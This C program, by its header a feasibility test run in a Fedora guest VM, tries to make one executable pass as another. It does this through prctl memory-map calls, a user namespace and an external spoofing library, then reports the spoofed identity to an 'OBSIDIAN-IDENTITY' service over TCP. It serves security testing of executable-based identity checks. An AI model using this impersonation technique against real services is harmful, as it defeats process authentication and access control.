/* PR_SET_MM_MAP / PR_SET_MM_EXE_FILE spoofing feasibility test.
 * Compiled and run inside the Fedora 44 guest as unprivileged uid 1501.
 * Tests Y (separate executable) trying to make itself appear as X.
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <dlfcn.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/prctl.h>
#include <netinet/in.h>
#include <sched.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/prctl.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <unistd.h>

#ifndef PR_SET_MM
#define PR_SET_MM 35
#endif
#ifndef PR_SET_MM_EXE_FILE
#define PR_SET_MM_EXE_FILE 13
#endif
#ifndef PR_SET_MM_MAP
#define PR_SET_MM_MAP 14
#endif
#ifndef PR_SET_MM_MAP_SIZE
#define PR_SET_MM_MAP_SIZE 15
#endif

/* Exact kernel layout from include/uapi/linux/prctl.h (104 bytes). */
struct my_prctl_mm_map {
    unsigned long long start_code;
    unsigned long long end_code;
    unsigned long long start_data;
    unsigned long long end_data;
    unsigned long long start_brk;
    unsigned long long brk;
    unsigned long long start_stack;
    unsigned long long arg_start;
    unsigned long long arg_end;
    unsigned long long env_start;
    unsigned long long env_end;
    unsigned long long auxv;
    unsigned int auxv_size;
    unsigned int exe_fd;
};

static unsigned long long stat_field(const char *line, int field)
{
    const char *rp = strrchr(line, ')');
    if (!rp)
        return 0;
    rp++;
    int cur = 2; /* field 2 (comm) ended at ')' */
    char buf[4096];
    snprintf(buf, sizeof(buf), "%s", rp);
    char *save = NULL;
    char *tok = strtok_r(buf, " \n", &save);
    while (tok) {
        cur++;
        if (cur == field)
            return strtoull(tok, NULL, 10);
        tok = strtok_r(NULL, " \n", &save);
    }
    return 0;
}

static void fill_valid_map(struct my_prctl_mm_map *map)
{
    FILE *f = fopen("/proc/self/stat", "r");
    char line[4096] = "";
    if (f) {
        if (!fgets(line, sizeof(line), f))
            line[0] = '\0';
        fclose(f);
    }
    memset(map, 0, sizeof(*map));
    map->start_code = stat_field(line, 26);
    map->end_code = stat_field(line, 27);
    map->start_stack = stat_field(line, 28);
    map->start_data = stat_field(line, 45);
    map->end_data = stat_field(line, 46);
    map->start_brk = stat_field(line, 47);
    map->brk = map->start_brk;
    map->arg_start = stat_field(line, 48);
    map->arg_end = stat_field(line, 49);
    map->env_start = stat_field(line, 50);
    map->env_end = stat_field(line, 51);
    map->auxv = 0;
    map->auxv_size = 0;
    map->exe_fd = (unsigned int)-1;
    if (map->start_code < 0x10000 || map->end_code <= map->start_code ||
        map->start_data < 0x10000 || map->end_data < map->start_data ||
        map->start_brk < 0x10000 || map->start_stack < 0x10000 ||
        map->arg_start < 0x10000 || map->arg_end < map->arg_start ||
        map->env_start < 0x10000 || map->env_end < map->env_start) {
        /* Synthetic valid ordered addresses if /proc/self/stat is unusual. */
        map->start_code = 0x400000ULL;
        map->end_code = 0x401000ULL;
        map->start_data = 0x402000ULL;
        map->end_data = 0x403000ULL;
        map->start_brk = 0x404000ULL;
        map->brk = 0x405000ULL;
        map->start_stack = 0x7ffffff00000ULL;
        map->arg_start = 0x406000ULL;
        map->arg_end = 0x407000ULL;
        map->env_start = 0x408000ULL;
        map->env_end = 0x409000ULL;
        printf("FALLBACK_SYNTHETIC_MAP_USED\n");
    }
}

static void print_map(const char *tag, const struct my_prctl_mm_map *m)
{
    printf("%s map start_code=0x%llx end_code=0x%llx start_data=0x%llx "
           "end_data=0x%llx start_brk=0x%llx brk=0x%llx start_stack=0x%llx "
           "arg=0x%llx-0x%llx env=0x%llx-0x%llx size=%zu\n",
           tag, m->start_code, m->end_code, m->start_data, m->end_data,
           m->start_brk, m->brk, m->start_stack,
           m->arg_start, m->arg_end, m->env_start, m->env_end, sizeof(*m));
    fflush(stdout);
}

static void report_exe(const char *tag)
{
    char buf[512];
    ssize_t r = readlink("/proc/self/exe", buf, sizeof(buf) - 1);
    if (r > 0)
        buf[r] = '\0';
    else
        snprintf(buf, sizeof(buf), "unavailable");
    printf("%s exe=%s\n", tag, buf);
    fflush(stdout);
}

static void report_status(const char *tag)
{
    FILE *f = fopen("/proc/self/status", "r");
    char line[512];
    printf("%s uid=%d euid=%d\n", tag, (int)getuid(), (int)geteuid());
    if (!f)
        return;
    while (fgets(line, sizeof(line), f)) {
        if (strncmp(line, "Cap", 3) == 0 ||
            strncmp(line, "NoNewPrivs", 10) == 0 ||
            strncmp(line, "Seccomp", 7) == 0)
            printf("%s %s", tag, line);
    }
    fclose(f);
    fflush(stdout);
}

static void try_exe_file(const char *tag, int fd)
{
    errno = 0;
    long rc = prctl(PR_SET_MM, PR_SET_MM_EXE_FILE, fd, 0L, 0L);
    int e = errno;
    printf("TEST=%s syscall=prctl(PR_SET_MM,PR_SET_MM_EXE_FILE,fd=%d) "
           "rc=%ld errno=%d (%s)\n",
           tag, fd, rc, e, e ? strerror(e) : "none");
    fflush(stdout);
    report_exe(tag);
}

static void try_mm_map(const char *tag, struct my_prctl_mm_map *map,
                       unsigned int exe_fd, int set_fd)
{
    map->exe_fd = exe_fd;
    errno = 0;
    long rc = prctl(PR_SET_MM, PR_SET_MM_MAP, map, sizeof(*map), 0L);
    int e = errno;
    printf("TEST=%s syscall=prctl(PR_SET_MM,PR_SET_MM_MAP,map,sizeof=%zu,0) "
           "exe_fd=%s value=%u rc=%ld errno=%d (%s)\n",
           tag, sizeof(*map), set_fd ? "set" : "unset",
           exe_fd, rc, e, e ? strerror(e) : "none");
    fflush(stdout);
    report_exe(tag);
}

static void connect_once(const char *ip, long port, const char *case_id)
{
    struct sockaddr_in dst;
    memset(&dst, 0, sizeof(dst));
    dst.sin_family = AF_INET;
    if (inet_pton(AF_INET, ip, &dst.sin_addr) != 1)
        return;
    dst.sin_port = htons((uint16_t)port);
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0)
        return;
    if (connect(fd, (struct sockaddr *)&dst, sizeof(dst)) != 0) {
        printf("SPOOF_CONNECT_FAIL case=%s errno=%d (%s)\n",
               case_id, errno, strerror(errno));
        fflush(stdout);
        close(fd);
        return;
    }
    char exe[512] = "unavailable";
    ssize_t r = readlink("/proc/self/exe", exe, sizeof(exe) - 1);
    if (r > 0)
        exe[r] = '\0';
    char payload[1024];
    int n = snprintf(payload, sizeof(payload),
                     "OBSIDIAN-IDENTITY/1 case=%s client=Yspoof pid=%ld exe=%s\n",
                     case_id, (long)getpid(), exe);
    (void)send(fd, payload, (size_t)n, 0);
    char ack[256];
    (void)recv(fd, ack, sizeof(ack), 0);
    close(fd);
    printf("SPOOF_CONNECT_DONE case=%s pid=%ld exe=%s\n",
           case_id, (long)getpid(), exe);
    fflush(stdout);
}

int main(int argc, char **argv)
{
    if (argc != 2 && argc != 4) {
        fprintf(stderr, "usage: %s <target-X-executable> [ip port]\n", argv[0]);
        return 2;
    }
    const char *target = argv[1];
    const char *ip = argc == 4 ? argv[2] : NULL;
    long port = argc == 4 ? strtol(argv[3], NULL, 10) : 0;
    int xfd = open(target, O_RDONLY);
    if (xfd < 0) {
        printf("OPEN_TARGET_FAIL errno=%d (%s)\n", errno, strerror(errno));
        return 3;
    }
    struct stat st;
    if (fstat(xfd, &st) == 0)
        printf("TARGET=%s dev=%llu ino=%llu mode=%o\n", target,
               (unsigned long long)st.st_dev,
               (unsigned long long)st.st_ino, st.st_mode);
    report_exe("INITIAL");
    report_status("INITIAL");

    unsigned int ksize = 0;
    errno = 0;
    long szrc = prctl(PR_SET_MM, PR_SET_MM_MAP_SIZE, &ksize, 0L, 0L);
    int szerr = errno;
    printf("PR_SET_MM_MAP_SIZE rc=%ld kernel_size=%u host_struct_size=%zu "
           "errno=%d (%s)\n",
           szrc, ksize, sizeof(struct my_prctl_mm_map), szerr,
           szerr ? strerror(szerr) : "none");
    fflush(stdout);

    struct my_prctl_mm_map valid;
    fill_valid_map(&valid);
    print_map("VALID_CURRENT", &valid);

    try_exe_file("unprivileged_exe_file_fd", xfd);
    try_exe_file("unprivileged_exe_file_minus1", -1);
    try_mm_map("unprivileged_mm_map_exe_fd_set", &valid, (unsigned int)xfd, 1);
    try_mm_map("unprivileged_mm_map_exe_fd_unset", &valid, (unsigned int)-1, 0);
    try_mm_map("unprivileged_mm_map_exe_fd_zero", &valid, 0, 1);

    /* Invalid zero map: shows validation error versus capability error. */
    struct my_prctl_mm_map zero;
    memset(&zero, 0, sizeof(zero));
    try_mm_map("unprivileged_zero_map_exe_fd_set", &zero, (unsigned int)xfd, 1);

    typedef void (*spoof_fn_t)(int, unsigned long, unsigned long,
                               const void *, unsigned int,
                               const void *, unsigned int,
                               const char *, unsigned int);
    void *sh = dlopen("/opt/obsidian-identity/lib/libspoof.so",
                      RTLD_NOW | RTLD_LOCAL);
    spoof_fn_t spoof_fn = sh ? (spoof_fn_t)dlsym(sh, "spoof_after_unmap") : NULL;
    if (!spoof_fn) {
        const char *de = dlerror();
        printf("LIBSPOOF_UNAVAILABLE dlerror=%s\n", de ? de : "unknown");
    }

    uid_t orig_uid = getuid();
    gid_t orig_gid = getgid();
    errno = 0;
    int urc = unshare(CLONE_NEWUSER);
    int uerr = errno;
    printf("TEST=unshare(CLONE_NEWUSER) rc=%d errno=%d (%s)\n",
           urc, uerr, uerr ? strerror(uerr) : "none");
    fflush(stdout);
    int userns_ready = 0;
    if (urc == 0) {
        FILE *f = fopen("/proc/self/setgroups", "w");
        if (f) {
            fputs("deny\n", f);
            fclose(f);
        }
        char mapbuf[64];
        snprintf(mapbuf, sizeof(mapbuf), "0 %d 1\n", (int)orig_uid);
        f = fopen("/proc/self/uid_map", "w");
        if (f) {
            if (fputs(mapbuf, f) < 0)
                printf("UID_MAP_WRITE_FAIL errno=%d (%s)\n", errno, strerror(errno));
            fclose(f);
        } else {
            printf("UID_MAP_OPEN_FAIL errno=%d (%s)\n", errno, strerror(errno));
        }
        snprintf(mapbuf, sizeof(mapbuf), "0 %d 1\n", (int)orig_gid);
        f = fopen("/proc/self/gid_map", "w");
        if (f) {
            if (fputs(mapbuf, f) < 0)
                printf("GID_MAP_WRITE_FAIL errno=%d (%s)\n", errno, strerror(errno));
            fclose(f);
        } else {
            printf("GID_MAP_OPEN_FAIL errno=%d (%s)\n", errno, strerror(errno));
        }
        if (setresgid(0, 0, 0) != 0)
            printf("SETRESGID_FAIL errno=%d (%s)\n", errno, strerror(errno));
        if (setresuid(0, 0, 0) != 0)
            printf("SETRESUID_FAIL errno=%d (%s)\n", errno, strerror(errno));
        userns_ready = (geteuid() == 0);
        report_status("USERNS_ROOT");
        report_exe("USERNS_ROOT_BEFORE");
        try_exe_file("userns_exe_file_fd", xfd);
        struct my_prctl_mm_map valid_userns;
        fill_valid_map(&valid_userns);
        print_map("USERNS_VALID_CURRENT", &valid_userns);
        try_mm_map("userns_mm_map_exe_fd_set", &valid_userns,
                   (unsigned int)xfd, 1);
        try_mm_map("userns_mm_map_exe_fd_unset", &valid_userns,
                   (unsigned int)-1, 0);

        /* Test whether unmapping the old executable allows mm->exe_file
         * replacement while code runs from a separate shared object. */
        if (userns_ready && spoof_fn && ip && port > 0) {
            char exe_path[512] = "";
            ssize_t er = readlink("/proc/self/exe", exe_path, sizeof(exe_path) - 1);
            if (er > 0)
                exe_path[er] = '\0';
            unsigned long min_start = ~0UL, max_end = 0;
            FILE *mf = fopen("/proc/self/maps", "r");
            char line[1024];
            while (mf && fgets(line, sizeof(line), mf)) {
                if (exe_path[0] && strstr(line, exe_path)) {
                    unsigned long s = 0, e = 0;
                    if (sscanf(line, "%lx-%lx", &s, &e) == 2) {
                        if (s < min_start)
                            min_start = s;
                        if (e > max_end)
                            max_end = e;
                    }
                }
            }
            if (mf)
                fclose(mf);
            struct my_prctl_mm_map unmap_map;
            fill_valid_map(&unmap_map);
            unmap_map.exe_fd = (unsigned int)xfd;
            struct sockaddr_in dst;
            memset(&dst, 0, sizeof(dst));
            dst.sin_family = AF_INET;
            if (inet_pton(AF_INET, ip, &dst.sin_addr) != 1 ||
                max_end <= min_start) {
                printf("SPOOF_UNMAP_NOT_TESTED ip_parse_or_maps_failed\n");
            } else {
                dst.sin_port = htons((uint16_t)port);
                char payload[256];
                int plen = snprintf(payload, sizeof(payload),
                                    "OBSIDIAN-IDENTITY/1 case=spoof_userns_unmap "
                                    "client=Yspoof pid=%ld exe=%s\n",
                                    (long)getpid(), exe_path);
                printf("SPOOF_UNMAP_CALL start=0x%lx end=0x%lx\n",
                       min_start, max_end);
                fflush(stdout);
                spoof_fn(xfd, min_start, max_end, &unmap_map,
                         (unsigned int)sizeof(unmap_map), &dst,
                         (unsigned int)sizeof(dst), payload,
                         (unsigned int)plen);
                printf("SPOOF_UNMAP_RETURNED\n");
                fflush(stdout);
            }
        }
    }
    if (ip && port > 0)
        connect_once(ip, port, "spoof_final");
    close(xfd);
    return 0;
}
